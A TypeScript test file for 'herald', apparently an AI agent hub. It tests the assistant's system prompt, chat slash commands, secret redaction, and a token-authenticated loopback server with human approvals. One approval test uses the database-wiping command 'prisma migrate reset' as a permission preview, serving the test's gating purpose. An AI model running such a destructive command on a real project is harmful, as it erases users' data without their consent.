    expect(prompt).toContain("/usr/local/bin/herald task approve <approval-id> or task deny <approval-id>");
    expect(prompt).toContain("/usr/local/bin/herald task cancel <task-id>");
    expect(prompt).toContain("/usr/local/bin/herald task retry <task-id>");
    expect(prompt).not.toContain("task approve <id>");
    expect(prompt).toContain("/usr/local/bin/herald project list");
    // Task 21 (chat-ops spec §5.4): the recurring-work protocol line + the
    // system timezone, rendered with the same binary name as the other lines.
    expect(prompt).toContain(renderCronProtocolLine("/usr/local/bin/herald"));
    expect(prompt).toContain(
      'Recurring work: create a cron job with `/usr/local/bin/herald cron add --id <id> (--cron "<expr>" [--timezone <tz>] | --interval <10m>) [--project <slug>] --prompt "<self-contained instruction>"`',
    );
    // Task 40 (memory-facts II spec §4.2): the chat protocol line names --project, so a job about
    // one repository gets its facts; the grammar goes through the same `cron add` parser as the CLI.
    expect(prompt).toContain(
      "set --project <slug> when the job is about one configured repository: its facts file then reaches every run;",
    );
    expect(prompt).toContain("change or stop them with `/usr/local/bin/herald cron pause|resume|remove <id>`");
    expect(prompt).toContain(`Profile timezone: ${systemTimezone()}`);
    // bun test runs under TZ=UTC; a real zone looks like Europe/Berlin.
    expect(systemTimezone()).toMatch(/^([A-Za-z]+(\/[A-Za-z0-9_+-]+)+|UTC)$/);
    // Still the last paragraph (spec §3.7).
    expect(prompt.endsWith(`\n${MEDIA_PROTOCOL_LINE}\n`)).toBe(true);
    expect(prompt).toContain("plan-before-queue");
    expect(prompt).toContain("coordinator-first");
    expect(prompt).toContain("--complex");
    expect(prompt).toContain("project add");
    expect(prompt).toContain("root-cause-and-diff-review");
    expect(prompt).toContain("--no-verify");
    expect(prompt).toContain("daemon.token");
    expect(prompt).toContain("worktrees");
    expect(prompt).toContain("### PR Flow");
    expect(prompt).toContain("Ship it in small PRs.");
    expect(prompt).not.toContain(SECRET);
    // Deterministic and no workflows section when none are given.
    expect(prompt).toBe(buildHubSystemPrompt(config, "/usr/local/bin/herald", {
      workflowTexts: [{ name: "PR Flow", content: "Ship it in small PRs." }],
    }));
    const bare = buildHubSystemPrompt(config, "herald");
    expect(bare).toContain("herald task list");
    expect(bare).not.toContain("User workflows");
  });

  // Persona and memory (chat-ops spec §7, Task 23).
  test("buildHubSystemPrompt: persona first, user and memory right after the profile lines; empty texts keep it byte-identical", () => {
    const config = makeConfig();
    const bare = buildHubSystemPrompt(config, "herald");
    expect(buildHubSystemPrompt(config, "herald", { memory: { persona: "", user: "", memory: "", files: [], warnings: [] } })).toBe(bare);
    expect(bare).not.toContain("About the user:");
    expect(bare).not.toContain("Hub memory:");

    const withMemory = buildHubSystemPrompt(config, "herald", {
      memory: {
        persona: "You are a calm, direct assistant.",
        user: "- Prefers short answers",
        memory: "- Prod runs on port 47310",
        files: [],
        warnings: [],
      },
    });
    expect(withMemory.startsWith("You are a calm, direct assistant.\n\nYou are the herald assistant")).toBe(true);
    const profile = withMemory.indexOf("Hub model: ");
    const user = withMemory.indexOf("About the user:\n- Prefers short answers");
    const hubMemory = withMemory.indexOf("Hub memory:\n- Prod runs on port 47310");
    const projects = withMemory.indexOf("\nProjects:\n");
    expect(profile).toBeGreaterThan(0);
    expect(user).toBeGreaterThan(profile);
    expect(hubMemory).toBeGreaterThan(user);
    expect(projects).toBeGreaterThan(hubMemory);
    // Still the last paragraph (spec §3.7).
    expect(withMemory.endsWith(`\n${MEDIA_PROTOCOL_LINE}\n`)).toBe(true);
  });

  test("buildHubSystemPrompt clamps each memory text to its memory.*MaxChars limit (custom limits too)", () => {
    const config = makeConfig();
    const prompt = buildHubSystemPrompt(config, "herald", {
      memory: { persona: "P".repeat(1600), user: "U".repeat(2600), memory: "M".repeat(2500), files: [], warnings: [] },
    });
    expect(prompt.startsWith("P".repeat(1500))).toBe(true);
    expect(prompt.startsWith("P".repeat(1501))).toBe(false);
    expect(prompt).toContain(`About the user:\n${"U".repeat(2500)}\n`);
    expect(prompt).not.toContain("U".repeat(2501));
    // Exactly at the limit: kept whole.
    expect(prompt).toContain(`Hub memory:\n${"M".repeat(2500)}\n`);
    const small = appConfigSchema.parse({
      profile: "tests",
      projects: [{ slug: "demo", paths: [PROJECT_PATH] }],
      memory: { soulMaxChars: 10, userMaxChars: 4, memoryMaxChars: 2500 },
    });
    const clamped = buildHubSystemPrompt(small, "herald", {
      memory: { persona: "0123456789ABC", user: "ABCD-EFGH", memory: "", files: [], warnings: [] },
    });
    expect(clamped.startsWith("0123456789\n\nYou are the herald assistant")).toBe(true);
    expect(clamped).toContain("About the user:\nABCD\n");
    expect(clamped).not.toContain("EFGH");
  });

  test("the memory protocol line (spec §7) is always in the hub prompt, rendered with the CLI name", () => {
    const prompt = buildHubSystemPrompt(makeConfig(), "/opt/bin/herald");
    expect(prompt).toContain(renderMemoryProtocolLine("/opt/bin/herald"));
    expect(prompt).toContain(
      'save it at once: /opt/bin/herald memory add "<short declarative fact>" [--to user]. Correct an entry with /opt/bin/herald memory patch "<old words>" --with "<new text>"; remove entries that are no longer true (/opt/bin/herald memory remove "<substring>"). For a fact about one project: /opt/bin/herald memory add "<fact>" --project <slug> (it reaches every worker and judge of that project; /opt/bin/herald memory show --project <slug> reads it). Keep the files within their limits (`/opt/bin/herald memory show` prints the size).',
    );
    // Task 30: the full-file rule (memory-facts spec §3.3) closes the line.
    expect(prompt).toContain(
      "When memory add refuses because the file is at its limit, run /opt/bin/herald memory consolidate [--to <file>] [--project <slug>] and retry.",
    );
    expect(renderMemoryProtocolLine("/opt/bin/herald").endsWith("memory consolidate [--to <file>] [--project <slug>] and retry.")).toBe(true);
    // The project facts themselves never enter the hub prompt (memory-facts spec §3.2).
    expect(prompt).not.toContain("Project facts (");
    // It sits in the CLI block, right after the cron line.
    const cron = prompt.indexOf(renderCronProtocolLine("/opt/bin/herald"));
    const memory = prompt.indexOf(renderMemoryProtocolLine("/opt/bin/herald"));
    expect(cron).toBeGreaterThan(0);
    expect(memory).toBe(cron + renderCronProtocolLine("/opt/bin/herald").length + 1);
  });

  test("loadMemoryFiles is read on every session start (never on a warm turn) and its warnings reach the log", async () => {
    let current: MemoryFiles = { persona: "Persona v1", user: "- user v1", memory: "- memory v1", files: [], warnings: [] };
    const logged: string[] = [];
    let calls = 0;
    const h = makeHarness([{ text: "one" }, { text: "two" }, { text: "three" }, { text: "warm" }], {
      loadMemoryFiles: () => {
        calls += 1;
        return current;
      },
      log: (message) => logged.push(message),
      timeouts: { acpIdleTimeoutMs: 60, approvalTimeoutMs: 200 },
    });

    await h.orch.handleUserMessage("cli", "one");
    await h.orch.idle();
    expect(calls).toBe(1);
    const first = h.runner.startCalls[0]!.systemPromptAppend!;
    expect(first.startsWith("Persona v1\n\n")).toBe(true);
    expect(first).toContain("About the user:\n- user v1");
    expect(first).toContain("Hub memory:\n- memory v1");
    expect(logged).toEqual([]);

    // A warm turn reuses the session: no file read, the prompt stays as it started.
    await h.orch.handleUserMessage("cli", "warm");
    await h.orch.idle();
    expect(calls).toBe(1);
    expect(h.runner.startCalls).toHaveLength(1);

    // "memory add" between sessions: the next session (/new) sees the new fact.
    current = { ...current, user: "- user v1\n- user v2" };
    await h.orch.handleCommand("cli", "/new");
    await h.orch.handleUserMessage("cli", "two");
    await h.orch.idle();
    expect(calls).toBe(2);
    const second = h.runner.startCalls[1]!.systemPromptAppend!;
    expect(second).toContain("- user v2");
    expect(second).toContain("- user v1");

    // A truncated file is reported once per session start.
    current = {
      persona: "P",
      user: "U",
      memory: "M",
      files: [],
      warnings: ["memory.md is 3000 chars after comments, over its limit of 2500 (memory.memoryMaxChars)"],
    };
    await h.orch.handleCommand("cli", "/new");
    await h.orch.handleUserMessage("cli", "three");
    await h.orch.idle();
    expect(calls).toBe(3);
    expect(logged).toEqual([
      "memory file truncated: memory.md is 3000 chars after comments, over its limit of 2500 (memory.memoryMaxChars)",
    ]);
  });

  test("skillsIndex is appended verbatim after the workflows block; blank/empty/undefined are omitted", () => {
    // Skills disabled: the chat protocol (Task 16) stays out, so the index
    // tests below stay byte-exact.
    const config = makeConfig({ skills: { enabled: false } });
    const bare = buildHubSystemPrompt(config, "herald");

    // Undefined / empty / whitespace-only keep today's output byte-identical.
    expect(buildHubSystemPrompt(config, "herald", {})).toBe(bare);
    expect(buildHubSystemPrompt(config, "herald", { skillsIndex: "" })).toBe(bare);
    expect(buildHubSystemPrompt(config, "herald", { skillsIndex: "   \n\t " })).toBe(bare);

    // A non-blank index is appended verbatim (not trimmed), separated by one
    // blank line, before the file-delivery protocol paragraph (spec §3.7)
    // that always closes the prompt.
    const index = "Skills:\n- alpha — Use when alpha applies.  ";
    const withIndex = buildHubSystemPrompt(config, "herald", { skillsIndex: index });
    const bareHead = bare.slice(0, bare.lastIndexOf(MEDIA_PROTOCOL_LINE));
    expect(withIndex).toBe(`${bareHead}${index}\n\n${MEDIA_PROTOCOL_LINE}\n`);

    // Order: workflows block first, then the skills index.
    const both = buildHubSystemPrompt(config, "herald", {
      workflowTexts: [{ name: "PR Flow", content: "Ship it in small PRs." }],
      skillsIndex: index,
    });
    const workflowsOnly = buildHubSystemPrompt(config, "herald", {
      workflowTexts: [{ name: "PR Flow", content: "Ship it in small PRs." }],
    });
    expect(both.indexOf("### PR Flow")).toBeLessThan(both.indexOf("Skills:"));
    expect(both.indexOf("Skills:")).toBeLessThan(both.indexOf(MEDIA_PROTOCOL_LINE));
    const workflowsHead = workflowsOnly.slice(0, workflowsOnly.lastIndexOf(MEDIA_PROTOCOL_LINE));
    expect(both).toBe(`${workflowsHead}${index}\n\n${MEDIA_PROTOCOL_LINE}\n`);
  });

  test("the chat skills protocol (spec §7.3) follows the index when skills are enabled — also with an empty index — and is absent when disabled", () => {
    const index = "Skills:\n- alpha — Use when alpha applies.";
    const enabled = makeConfig();
    expect(enabled.skills.enabled).toBe(true);

    // Under the index, separated by one blank line, using the cliBinPath.
    const withIndex = buildHubSystemPrompt(enabled, "/usr/local/bin/herald", { skillsIndex: index });
    expect(withIndex).toContain(index);
    expect(withIndex.indexOf(index)).toBeLessThan(withIndex.indexOf("Skills protocol:"));
    expect(withIndex).toContain("/usr/local/bin/herald skill show <name>");
    expect(withIndex).toContain("/usr/local/bin/herald skill create --name <kebab-name>");
    expect(withIndex).toContain("/usr/local/bin/herald skill patch <name> --mode append --file <path>");
    expect(withIndex.endsWith("\n")).toBe(true);

    // Even without any skill the assistant must know how to save the first one.
    const emptyIndex = buildHubSystemPrompt(enabled, "herald");
    expect(emptyIndex).toContain("Skills protocol:");
    expect(emptyIndex).toContain("herald skill create --name <kebab-name>");
    expect(emptyIndex).toContain("herald skill patch <name> --mode append");

    // Disabled: nothing about skills is appended.
    const disabled = buildHubSystemPrompt(makeConfig({ skills: { enabled: false } }), "herald");
    expect(disabled).not.toContain("Skills protocol:");
    expect(disabled).not.toContain("skill create --name");
    expect(disabled).not.toContain("skill patch <name>");

    // The protocol block is exactly renderChatSkillsProtocol, once, followed
    // by the file-delivery protocol (spec §3.7) that closes every prompt.
    const protocol = renderChatSkillsProtocol({ cliBinPath: "herald" });
    const disabledBare = buildHubSystemPrompt(makeConfig({ skills: { enabled: false } }), "herald");
    const disabledHead = disabledBare.slice(0, disabledBare.lastIndexOf(MEDIA_PROTOCOL_LINE));
    expect(emptyIndex).toBe(`${disabledHead}${protocol}\n\n${MEDIA_PROTOCOL_LINE}\n`);
    expect(emptyIndex.split("Skills protocol:").length).toBe(2);
  });

  test("the file-delivery protocol (spec §3.7) is the hub prompt's own final paragraph", () => {
    const prompt = buildHubSystemPrompt(makeConfig(), "herald", {
      workflowTexts: [{ name: "PR Flow", content: "Ship it in small PRs." }],
      skillsIndex: "Skills:\n- alpha — Use when alpha applies.",
    });
    expect(prompt).toContain(MEDIA_PROTOCOL_LINE);
    expect(prompt.endsWith(`\n${MEDIA_PROTOCOL_LINE}\n`)).toBe(true);
    expect(prompt).toContain("MEDIA:/absolute/path");
    expect(prompt).toContain("Never send files that contain secrets.");
  });
});

// ---------------------------------------------------------------------------
// Hub skills injection + /skills (Task 14 part A)
// ---------------------------------------------------------------------------

describe("hub skills injection", () => {
  test("CHAT_COMMANDS pins the sixteen implemented slash commands (with /status, /update, /retro, /doctor and NO /upgrade)", () => {
    expect([...HubOrchestrator.CHAT_COMMANDS]).toEqual([
      "new",
      "stop",
      "usage",
      "status",
      "tasks",
      "skills",
      "loop",
      "search",
      "model",
      "intake",
      "sleep",
      "task",
      "wave",
      "update",
      "retro",
      "doctor",
    ]);
    expect(HubOrchestrator.CHAT_COMMANDS).not.toContain("upgrade");
  });

  test("/retro [days] validates 1..90, runs locally, redacts secrets, and never starts a model turn", async () => {
    const requestedDays: number[] = [];
    const h = makeHarness([], {
      runRetro: (days) => {
        requestedDays.push(days);
        return `📊 Herald retro (last ${days}d)\nsecret=${SECRET}`;
      },
    });

    // Default 7 days
    const defRes = await h.orch.handleUserMessage("cli", "/retro");
    expect(defRes.ok).toBe(true);
    expect(defRes.command).toBe("retro");
    expect(defRes.text).toContain("last 7d");
    expect(defRes.text).toContain("[REDACTED]");
    expect(defRes.text).not.toContain(SECRET);

    // Explicit valid window
    const customRes = await h.orch.handleUserMessage("telegram", "/retro 30");
    expect(customRes.ok).toBe(true);
    expect(customRes.command).toBe("retro");
    expect(customRes.text).toContain("last 30d");
    expect(requestedDays).toEqual([7, 30]);

    // Invalid day arguments
    for (const bad of ["/retro 0", "/retro 91", "/retro -5", "/retro abc", "/retro 7 extra"]) {
      const res = await h.orch.handleUserMessage("cli", bad);
      expect(res.ok).toBe(false);
      expect(res.command).toBe("retro");
      expect(res.reason).toBe("invalid");
      expect(res.text).toContain("Usage: /retro [days]");
    }
    expect(requestedDays).toEqual([7, 30]);
    expect(h.runner.prompts).toHaveLength(0);
  });

  test("/doctor runs lightweight check, deduplicates concurrent calls, redacts secrets, and never starts a model turn", async () => {
    let calls = 0;
    const seenForce: boolean[] = [];
    let releaseDoctor: () => void = () => {};
    const h = makeHarness([], {
      runDoctor: async (opts) => {
        calls += 1;
        seenForce.push(opts?.force === true);
        if (calls === 1) {
          await new Promise<void>((resolve) => {
            releaseDoctor = resolve;
          });
        }
        return `✅ Herald doctor — all checks healthy (${SECRET})`;
      },
    });

    // Concurrent calls share the same in-flight run
    const p1 = h.orch.handleUserMessage("cli", "/doctor");
    const p2 = h.orch.handleUserMessage("telegram", "/doctor");
    releaseDoctor();
    const [r1, r2] = await Promise.all([p1, p2]);
    expect(calls).toBe(1);
    expect(r1.ok).toBe(true);
    expect(r1.command).toBe("doctor");
    expect(r1.text).toContain("Herald doctor — all checks healthy");
    expect(r1.text).not.toContain(SECRET);
    expect(r1.text).toContain("[REDACTED]");
    expect(r2.ok).toBe(true);

    // /doctor refresh passes force: true
    const r3 = await h.orch.handleUserMessage("cli", "/doctor refresh");
    expect(r3.ok).toBe(true);
    expect(seenForce).toEqual([false, true]);

    // Invalid argument returns usage
    const bad = await h.orch.handleUserMessage("cli", "/doctor bogus");
    expect(bad.ok).toBe(false);
    expect(bad.command).toBe("doctor");
    expect(bad.reason).toBe("invalid");
    expect(bad.text).toContain("Usage: /doctor");
    expect(h.runner.prompts).toHaveLength(0);
  });

  test("/update checks updates and /update now posts restarting notice, awaits delivery, then triggers restart", async () => {
    const timeline: string[] = [];
    let checkResponse: { current: string; latest: string; updateAvailable: boolean; checkedAt: number } | null = {
      current: "0.20.0",
      latest: "0.20.0",
      updateAvailable: false,
      checkedAt: 1000,
    };

    const h = makeHarness([], {
      checkUpdate: async () => checkResponse,
      beforeUpdateRestart: async () => {
        timeline.push("flushed_delivery");
      },
      runUpdate: async () => {
        timeline.push("ran_upgrade");
        return {
          ok: true,
          status: "upgraded",
          method: "homebrew",
          current: "0.19.0",
          latest: "0.20.0",
          target: "0.20.0",
          restarted: false,
          restartScheduled: true,
          message: "Upgraded herald via Homebrew: v0.19.0 -> v0.20.0.",
          triggerRestart: () => {
            timeline.push("triggered_restart");
          },
        };
      },
    });

    // 1. Up to date
    const up = await h.orch.handleUserMessage("cli", "/update");
    expect(up.ok).toBe(true);
    expect(up.command).toBe("update");
    expect(up.text).toBe("✅ Herald is up to date (v0.20.0)");

    // 2. Update available -> hints /update now
    checkResponse = { current: "0.19.0", latest: "0.20.0", updateAvailable: true, checkedAt: 1001 };
    const avail = await h.orch.handleUserMessage("cli", "/update");
    expect(avail.ok).toBe(true);
    expect(avail.text).toContain("v0.19.0 -> v0.20.0");
    expect(avail.text).toContain("/update now");

    // 3. Offline registry
    checkResponse = null;
    const offline = await h.orch.handleUserMessage("cli", "/update");
    expect(offline.ok).toBe(false);
    expect(offline.text).toContain("Could not reach npm registry");

    // 4. /update now installs, posts notice, awaits beforeUpdateRestart, then calls triggerRestart
    const nowRes = await h.orch.handleUserMessage("cli", "/update now");
    expect(nowRes.ok).toBe(true);
    expect(nowRes.command).toBe("update");
    expect(nowRes.text).toBe("⏳ Updating Herald v0.19.0 -> v0.20.0 — restarting daemon…");
    expect(timeline).toEqual(["ran_upgrade", "flushed_delivery", "triggered_restart"]);

    // 5. /upgrade is NOT a registered chat command
    const unknownUpgrade = await h.orch.handleUserMessage("cli", "/upgrade");
    expect(unknownUpgrade).toEqual({ ok: false, reason: "unknown_command" });
  });

  test("/task, /task_<id>, /wave, and /wave_<id> inspect tasks and waves without a model turn", async () => {
    const { createWaveTasks } = await import("../src/kanban/state");
    const h = makeHarness([]);
    const [task] = createWaveTasks(h.db, "w_mobile", [
      { key: "a", title: "Ship mobile cards", projectSlug: "demo", workflow: "single-pass" },
    ]);

    const emptyTask = await h.orch.handleUserMessage("cli", "/task");
    expect(emptyTask.ok).toBe(false);
    expect(emptyTask.reason).toBe("empty");

    const missingTask = await h.orch.handleUserMessage("cli", "/task t_missing");
    expect(missingTask.ok).toBe(false);
    expect(missingTask.reason).toBe("not_found");

    const taskRes = await h.orch.handleUserMessage("cli", `/task ${task!.id}`);
    expect(taskRes.ok).toBe(true);
    expect(taskRes.command).toBe("task");
    expect(taskRes.text).toContain("# Ship mobile cards");

    const deepLinkTask = await h.orch.handleUserMessage("cli", `/task_${task!.id}`);
    expect(deepLinkTask.ok).toBe(true);
    expect(deepLinkTask.command).toBe("task");
    expect(deepLinkTask.text).toContain(task!.id);

    const listWavesRes = await h.orch.handleUserMessage("cli", "/wave");
    expect(listWavesRes.ok).toBe(true);
    expect(listWavesRes.text).toContain("w_mobile");

    const waveRes = await h.orch.handleUserMessage("cli", "/wave w_mobile");
    expect(waveRes.ok).toBe(true);
    expect(waveRes.command).toBe("wave");
    expect(waveRes.text).toContain("# Wave `w_mobile`");
    expect(waveRes.text).toContain("Ship mobile cards");

    const waveDeepLink = await h.orch.handleUserMessage("cli", "/wave_w_mobile");
    expect(waveDeepLink.ok).toBe(true);
    expect(waveDeepLink.text).toContain("# Wave `w_mobile`");

    const missingWave = await h.orch.handleUserMessage("cli", "/wave no_such_wave");
    expect(missingWave.ok).toBe(false);
    expect(missingWave.reason).toBe("not_found");
    expect(h.runner.prompts).toHaveLength(0);
  });

  test("/sleep reads status, validates args, updates via aliases, and works from telegram source", async () => {
    let sleepMode: "off" | "while-busy" | "always" = "off";
    const h = makeHarness([], {
      getSleepStatus: () => ({ mode: sleepMode, active: sleepMode === "always", backend: sleepMode === "always" ? "caffeinate" : "none" }),
      setPreventSleep: (mode) => {
        sleepMode = mode;
        return { ok: true as const, active: mode === "always", backend: mode === "always" ? "caffeinate" : "none" };
      },
    });

    const showRes = await h.orch.handleCommand("telegram", "/sleep");
    expect(showRes.ok).toBe(true);
    expect(h.events.some((e) => e.type === "message" && e.message.content.includes("Sleep prevention: off"))).toBe(true);

    const badRes = await h.orch.handleCommand("telegram", "/sleep bogus");
    expect(badRes.ok).toBe(false);
    expect(badRes.reason).toBe("invalid");

    const onRes = await h.orch.handleCommand("telegram", "/sleep on");
    expect(onRes.ok).toBe(true);
    expect<string>(sleepMode).toBe("always");
    expect(h.events.some((e) => e.type === "message" && e.message.content.includes("Sleep prevention set to always"))).toBe(true);

    const busyRes = await h.orch.handleCommand("cli", "/sleep busy");
    expect(busyRes.ok).toBe(true);
    expect<string>(sleepMode).toBe("while-busy");

    const offRes = await h.orch.handleCommand("telegram", "/sleep off");
    expect(offRes.ok).toBe(true);
    expect<string>(sleepMode).toBe("off");
  });

  test("/intake returns usage when empty and queues a wave-planning turn when given a goal", async () => {
    const h = makeHarness([{ text: "Proposed wave plan" }]);
    const empty = await h.orch.handleCommand("cli", "/intake");
    expect(empty.ok).toBe(false);
    expect(empty.reason).toBe("invalid");

    const planned = await h.orch.handleCommand("cli", "/intake Ship dark mode toggle");
    expect(planned.ok).toBe(true);
    await h.orch.idle();
    expect(h.runner.prompts).toHaveLength(1);
    expect(String(h.runner.prompts[0]!.prompt)).toContain("herald wave create");
    expect(String(h.runner.prompts[0]!.prompt)).toContain("Ship dark mode toggle");
  });

  test("the skillsIndex provider is evaluated on every ensureSession and reaches start and load", async () => {
    let current = "Skills v1";
    let calls = 0;
    const h = makeHarness([{ text: "one" }, { text: "two" }, { text: "three" }], {
      skillsIndex: () => {
        calls += 1;
        return current;
      },
      timeouts: { acpIdleTimeoutMs: 60, approvalTimeoutMs: 200 },
    });

    // Turn 1: fresh session receives the current index.
    await h.orch.handleUserMessage("cli", "one");
    await h.orch.idle();
    expect(calls).toBe(1);
    expect(h.runner.startCalls[0]!.systemPromptAppend).toContain("Profile: tests");
    // Task 16: the chat protocol now follows the index (skills enabled by default).
    expect(h.runner.startCalls[0]!.systemPromptAppend).toContain("\nSkills v1\n\nSkills protocol:");

    // After the idle reap the persisted session is loaded: the provider is
    // evaluated again and the LOADED session gets the fresh text.
    await pollUntil(() => h.events.some((event) => event.type === "session_reaped"));
    current = "Skills v2";
    await h.orch.handleUserMessage("cli", "two");
    await h.orch.idle();
    expect(calls).toBe(2);
    expect(h.runner.loadCalls).toHaveLength(1);
    expect(h.runner.loadCalls[0]!.opts!.systemPromptAppend).toContain("Skills v2");
    expect(h.runner.loadCalls[0]!.opts!.systemPromptAppend).not.toContain("Skills v1");

    // After /new the fresh session gets the NEW text again.
    await h.orch.handleCommand("cli", "/new");
    current = "Skills v3";
    await h.orch.handleUserMessage("cli", "three");
    await h.orch.idle();
    expect(calls).toBe(3);
    expect(h.runner.startCalls).toHaveLength(2);
    expect(h.runner.startCalls[1]!.systemPromptAppend).toContain("Skills v3");
    expect(h.runner.startCalls[1]!.systemPromptAppend).not.toContain("Skills v2");
  });

  test("a provider returning an empty string appends no skills block", async () => {
    const h = makeHarness([{ text: "ok" }], { skillsIndex: () => "" });
    await h.orch.handleUserMessage("cli", "hello");
    await h.orch.idle();
    const append = h.runner.startCalls[0]!.systemPromptAppend!;
    expect(append).toBe(buildHubSystemPrompt(h.config, "herald", { workflowTexts: undefined, skillsIndex: "" }));
    expect(append).toBe(buildHubSystemPrompt(h.config, "herald"));
  });

  test("/skills posts the rendered index and returns command skills", async () => {
    const h = makeHarness([], { skillsIndex: () => `Skills:\n- alpha — Use when alpha. token=${SECRET}` });
    const res = await h.orch.handleCommand("cli", "/skills");
    expect(res.ok).toBe(true);
    expect(res.command).toBe("skills");
    expect(res.text).toBe(`Skills:\n- alpha — Use when alpha. token=[REDACTED]`);
    expect(res.text).not.toContain(SECRET);
    expect(messageEvents(h.events).some((message) => message.content === res.text)).toBe(true);
  });

  test("/skills without a provider posts No skills yet.", async () => {
    const h = makeHarness([]);
    const res = await h.orch.handleCommand("telegram", "/SKILLS");
    expect(res.ok).toBe(true);
    expect(res.command).toBe("skills");
    expect(res.text).toBe("No skills yet.");
    expect(messageEvents(h.events).some((message) => message.content === "No skills yet.")).toBe(true);
  });

  test("/skills with a whitespace-only provider posts No skills yet.", async () => {
    const h = makeHarness([], { skillsIndex: () => "  \n" });
    const res = await h.orch.handleCommand("cli", "/skills");
    expect(res.text).toBe("No skills yet.");
  });
});

// ---------------------------------------------------------------------------
// WS server tests
// ---------------------------------------------------------------------------

describe("ws server", () => {
  test("auth, messages, approvals and websocket events over loopback", async () => {
    const h = makeHarness(
      [
        { text: "pong" },
        { permission: { title: "Run migration", preview: "prisma migrate reset" }, text: "migrated" },
        { text: "ok" },
      ],
      { timeouts: { acpIdleTimeoutMs: 5000, approvalTimeoutMs: 200 } },
    );
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    expect(handle.port).toBeGreaterThan(0);
    const base = handle.url;

    h.orch.postSystemMessage("seed line");

    // Auth
    expect((await fetch(`${base}/api/messages`)).status).toBe(401);
    const wrong = await fetch(`${base}/api/messages?after=0`, {
      headers: authHeaders("definitely-wrong"),
    });
    expect(wrong.status).toBe(401);
    expect(((await wrong.json()) as { error: string }).error).toBe("unauthorized");

    // Health is unauthenticated.
    const health = await fetch(`${base}/health`);
    expect(health.status).toBe(200);
    expect(await health.json()).toEqual({ ok: true });

    // Valid GET /api/messages
    const list = await fetch(`${base}/api/messages?after=0`, { headers: authHeaders(token) });
    expect(list.status).toBe(200);
    const listBody = (await list.json()) as { messages: { content: string }[] };
    expect(listBody.messages.some((message) => message.content === "seed line")).toBe(true);

    // Invalid query params
    expect((await fetch(`${base}/api/messages?after=abc`, { headers: authHeaders(token) })).status).toBe(400);
    expect((await fetch(`${base}/api/messages?limit=0`, { headers: authHeaders(token) })).status).toBe(400);

    // POST /api/messages
    const post = await fetch(`${base}/api/messages`, {
      method: "POST",
      headers: { ...authHeaders(token), "content-type": "application/json" },
      body: JSON.stringify({ content: "hi" }),
    });
    expect(post.status).toBe(202);
    expect(((await post.json()) as { ok: boolean }).ok).toBe(true);
    await h.orch.idle();
    expect(h.runner.prompts.some((prompt) => prompt.prompt === "hi")).toBe(true);

    // Invalid JSON body
    const bad = await fetch(`${base}/api/messages`, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: "{nope",
    });
    expect(bad.status).toBe(400);
    expect(((await bad.json()) as { error: string }).error).toBe("invalid_json");

    // Rejects non-cli sources
    const telegram = await fetch(`${base}/api/messages`, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: JSON.stringify({ content: "x", source: "telegram" }),
    });
    expect(telegram.status).toBe(400);

    // Approvals over HTTP
    await h.orch.handleUserMessage("cli", "migrate please");
    const event = await waitForEvent(h.events, "approval_needed");
    if (event.type !== "approval_needed") throw new Error("expected approval_needed");
    const approvalUrl = `${base}/api/approvals/${event.approval.approvalId}`;
    const approve = await fetch(approvalUrl, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: JSON.stringify({ allow: true, source: "cli" }),
    });
    expect(approve.status).toBe(200);
    expect(await approve.json()).toEqual({ ok: true, scope: "once", suggestedRule: null, taskId: null });
    const again = await fetch(approvalUrl, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: JSON.stringify({ allow: true, source: "cli" }),
    });
    expect(await again.json()).toEqual({ ok: false, reason: "already_resolved" });
    await h.orch.idle();

    // Non-boolean allow
    const badAllow = await fetch(approvalUrl, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: JSON.stringify({ allow: "yes" }),
    });
    expect(badAllow.status).toBe(400);

    // Unknown path / wrong method
    expect((await fetch(`${base}/api/nope`, { headers: authHeaders(token) })).status).toBe(404);
    const deleted = await fetch(`${base}/api/messages`, {
      method: "DELETE",
      headers: authHeaders(token),
    });
    expect(deleted.status).toBe(405);

    // WebSocket client
    const wsUrl = `${base.replace("http://", "ws://")}/ws`;
    const ws = new WebSocket(wsUrl, { headers: { authorization: `Bearer ${token}` } });
    const frames: { type: string; event?: { type: string; message?: { content: string; role: string } }; result?: { ok: boolean } }[] = [];
    ws.onmessage = (ev) => frames.push(JSON.parse(String(ev.data)) as (typeof frames)[number]);
    await new Promise<void>((resolve, reject) => {
      ws.onopen = () => resolve();
      ws.onerror = () => reject(new Error("websocket connection failed"));
    });

    // HTTP post mirrors into the open socket as an event frame.
    const post2 = await fetch(`${base}/api/messages`, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: JSON.stringify({ content: "over ws please" }),
    });
    expect(post2.status).toBe(202);
    await pollUntil(
      () => frames.some((frame) => frame.type === "event" && frame.event?.type === "message"),
      2000,
    );

    // Inbound socket message runs a turn and answers with a result frame.
    ws.send(JSON.stringify({ type: "message", content: "ping" }));
    await pollUntil(() => frames.some((frame) => frame.type === "result" && frame.result?.ok === true), 2000);
    await h.orch.idle();
    expect(h.runner.prompts.some((prompt) => prompt.prompt === "ping")).toBe(true);
    expect(
      frames.some(
        (frame) =>
          frame.type === "event" &&
          frame.event?.type === "message" &&
          frame.event.message?.content === "ok" &&
          frame.event.message?.role === "assistant",
      ),
    ).toBe(true);
    ws.close();

    // Non-loopback hosts are refused.
    await expect(
      startWsServer({ port: 0, token: "another-token", orchestrator: h.orch, db: h.db, host: "0.0.0.0" }),
    ).rejects.toThrow();

    // Payload too large
    const tiny = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db, maxBodyBytes: 16 });
    activeServers.push(tiny);
    const big = await fetch(`${tiny.url}/api/messages`, {
      method: "POST",
      headers: { ...authHeaders(token) },
      body: JSON.stringify({ content: "x".repeat(64) }),
    });
    expect(big.status).toBe(413);
    expect(((await big.json()) as { error: string }).error).toBe("payload_too_large");

    // close() resolves.
    await handle.close();
  });

  test("query params accept integer literals only; a throwing handler answers the socket with an error frame", async () => {
    const h = makeHarness([{ text: "never reached" }]);
    const token = "strict-token";
    // The orchestrator touches SQLite; when that throws inside the socket
    // handler the client must get an error frame (never an unhandled rejection).
    const throwing = new Proxy(h.orch, {
      get(target, prop, receiver) {
        if (prop === "handleUserMessage" || prop === "handleCommand") {
          return async () => {
            throw new Error("database is locked");
          };
        }
        const value = Reflect.get(target, prop, receiver);
        return typeof value === "function" ? value.bind(target) : value;
